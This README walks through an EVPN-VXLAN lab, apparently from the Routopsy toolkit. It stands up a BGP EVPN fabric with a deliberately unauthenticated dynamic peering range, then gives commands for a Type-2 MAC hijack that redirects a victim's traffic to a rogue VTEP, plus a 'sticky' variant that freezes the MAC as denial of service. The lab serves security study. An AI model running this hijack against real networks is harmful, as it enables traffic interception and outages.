# EVPN-VXLAN fabric lab — walkthrough

A VXLAN overlay driven by a **BGP EVPN control plane** (RFC 7432), the modern
alternative to the flood-and-learn data plane the [`vxlan/`](../vxlan) lab uses.
VTEPs don't learn `{MAC → remote VTEP}` from the wire; they **advertise MAC
reachability as EVPN Type-2 (MAC/IP) routes** over MP-BGP (AFI 25 L2VPN / SAFI
70 EVPN), reflected by a spine route-reflector.

This is the fabric the EVPN track attacks: a rogue VTEP that can peer the fabric's
BGP EVPN (at the route-reflector or a leaf) advertises a **Type-2 route for a
victim's MAC behind itself**, and every other VTEP installs `victim MAC → rogue
VTEP` — the control-plane analogue of the [`vxlan/`](../vxlan) data-plane FDB
poison, but fabric-wide and without touching the data plane. **Phase 0 (this
lab) stands up the clean fabric and proves the control plane works**; the
`attacker` node is wired into the underlay but left inert.

## Topology

```
                      spine  (iBGP route-reflector, lo 10.0.0.254)
                     /        |          \
       172.31.0.0/30 |  172.31.0.4/30   | 172.31.0.8/30   (OSPF underlay)
                   /          |            \
          leaf1 (VTEP      leaf2 (VTEP       attacker
          lo 10.0.0.1)     lo 10.0.0.2)     (rogue VTEP, inert in Phase 0,
             |                |              lo 10.0.0.66)
          host1 .11        host2 .12
        `------- L2 VNI 10100: 10.100.100.0/24 (dstport 4789) -------'
```

- **Underlay:** OSPF area 0 over the spine↔leaf /30s, distributing the `/32`
  loopbacks. The loopback is each VTEP's VXLAN source and its iBGP `update-source`.
- **Overlay control plane:** AS 65000 iBGP; leaves peer the spine for
  `address-family l2vpn evpn`; the spine is a `route-reflector-client` RR and has
  **no VTEP**. Each leaf runs `advertise-all-vni`, so `zebra` originates Type-3
  (per-VTEP IMET) and Type-2 (per-MAC) routes from the kernel VXLAN/bridge state.
- **Permissive peering (the attack premise):** the spine accepts a **dynamic**
  iBGP EVPN peer from the rogue-vantage subnet (`bgp listen range 172.31.0.8/30`),
  unauthenticated, and reflects its routes like any client. This models the
  unauthenticated-adjacency premise the rest of Routopsy relies on; it is what
  lets the `attacker` node open the session below. A static route redistributed
  into OSPF makes the rogue loopback `10.0.0.66` reachable so leaves can resolve
  the next-hop the attacker advertises.
- **Data plane:** `vxlan10100` (VNI 10100, `nolearning` — the control plane does
  the learning) bridged with the host access port in `br10` on each leaf.

## Run it

```bash
./deploy.sh      # modprobe vxlan, containerlab deploy
```

The fabric takes **~40s** to converge. OSPF may show `ExStart` briefly while the
underlay comes up — that is normal; wait for `Full`.

## Verify the control plane

```bash
# OSPF underlay up (spine sees both leaves Full):
sudo docker exec clab-routopsyevpn-spine vtysh -c "show ip ospf neighbor"

# EVPN session leaf -> spine RR (Established):
sudo docker exec clab-routopsyevpn-leaf1 vtysh -c "show bgp l2vpn evpn summary"

# The VNI learned from the kernel VXLAN netdev:
sudo docker exec clab-routopsyevpn-leaf1 vtysh -c "show evpn vni"

# Make the hosts talk so their MACs are learned + advertised as Type-2:
sudo docker exec clab-routopsyevpn-host1 ping -c3 10.100.100.12

# EVPN MAC table: host2's MAC is REMOTE via 10.0.0.2 (leaf2 loopback),
# carried by the control plane -- no data-plane flood-and-learn:
sudo docker exec clab-routopsyevpn-leaf1 vtysh -c "show evpn mac vni 10100"

# The raw Type-2 / Type-3 routes, per route-distinguisher:
sudo docker exec clab-routopsyevpn-leaf1 vtysh -c "show bgp l2vpn evpn"
```

Expected: `host1 ↔ host2` ping at 0% loss, and on leaf1 the EVPN MAC table shows
host1's MAC as `local` (on `eth2`) and host2's MAC as `remote` via `10.0.0.2`.
The `show bgp l2vpn evpn` output lists `[2]:…:[MAC]` (Type-2) and `[3]:…` (Type-3)
prefixes under both `10.0.0.1:2` (local) and `10.0.0.2:2` (reflected from leaf2).

## Tear down

```bash
./destroy.sh
```

## The attack: Type-2 MAC hijack

The `attacker` node sits on the underlay with a reachable loopback (10.0.0.66).
`routopsy --evpn-hijack` peers the spine RR's EVPN session from here (the
permissive `bgp listen range` accepts it) and originates a **Type-2 route for
host2's MAC pointing at 10.0.0.66**, with the VNI's auto Route Target
(`RT:65000:10100`), the VXLAN encapsulation community (`ET:8`) and a MAC-mobility
sequence that out-ranks the genuine route. Every VTEP re-installs
`host2 MAC → attacker`, so unicast for host2 is tunnelled to us from across the
whole fabric — the control-plane analogue of the `vxlan/` data-plane FDB poison.

First grab host2's MAC from the recon (or `show evpn mac`), then run the hijack
from the attacker netns, pointing it at the spine's rogue-vantage address:

```bash
# host2's MAC (the victim):
sudo docker exec clab-routopsyevpn-host2 cat /sys/class/net/eth1/address

# From the attacker node's network namespace, hold the session 60s:
sudo docker run --rm --net container:clab-routopsyevpn-attacker \
  -v ~/rsrc/src:/opt/src -e PYTHONPATH=/opt/src --entrypoint routopsy \
  routopsy:latest \
  --evpn-hijack 172.31.0.9 --evpn-asn 65000 \
  --evpn-local-ip 172.31.0.10 --evpn-router-id 10.0.0.66 \
  --evpn-victim-mac <HOST2_MAC> --evpn-vtep 10.0.0.66 \
  --evpn-vni 10100 --evpn-mobility-seq 10 --evpn-hold-time 60
```

While it holds the session, check leaf1 — the victim's MAC has moved to the
attacker's VTEP:

```bash
sudo docker exec clab-routopsyevpn-leaf1 \
  vtysh -c "show evpn mac vni 10100 mac <HOST2_MAC>"
#   Remote VTEP: 10.0.0.66   <-- was 10.0.0.2 (leaf2); now the attacker
#   Remote Seq: 10           <-- out-ranks the genuine seq 0
```

When the session drops (window elapses or Ctrl-C), Routopsy withdraws the route
and the fabric cleanly reverts host2's MAC to the real leaf2 (`10.0.0.2`).

`--evpn-sticky` sets the static/sticky bit instead: it pins the MAC harder but
trips the fabric's duplicate-address detection and **freezes the victim MAC
fabric-wide**, a noisier, longer-lasting DoS that does not cleanly revert. The
default (above) is the surgical interception.

See the EVPN wiki page (published once the track lands) for the defender-facing
per-attack threat model.
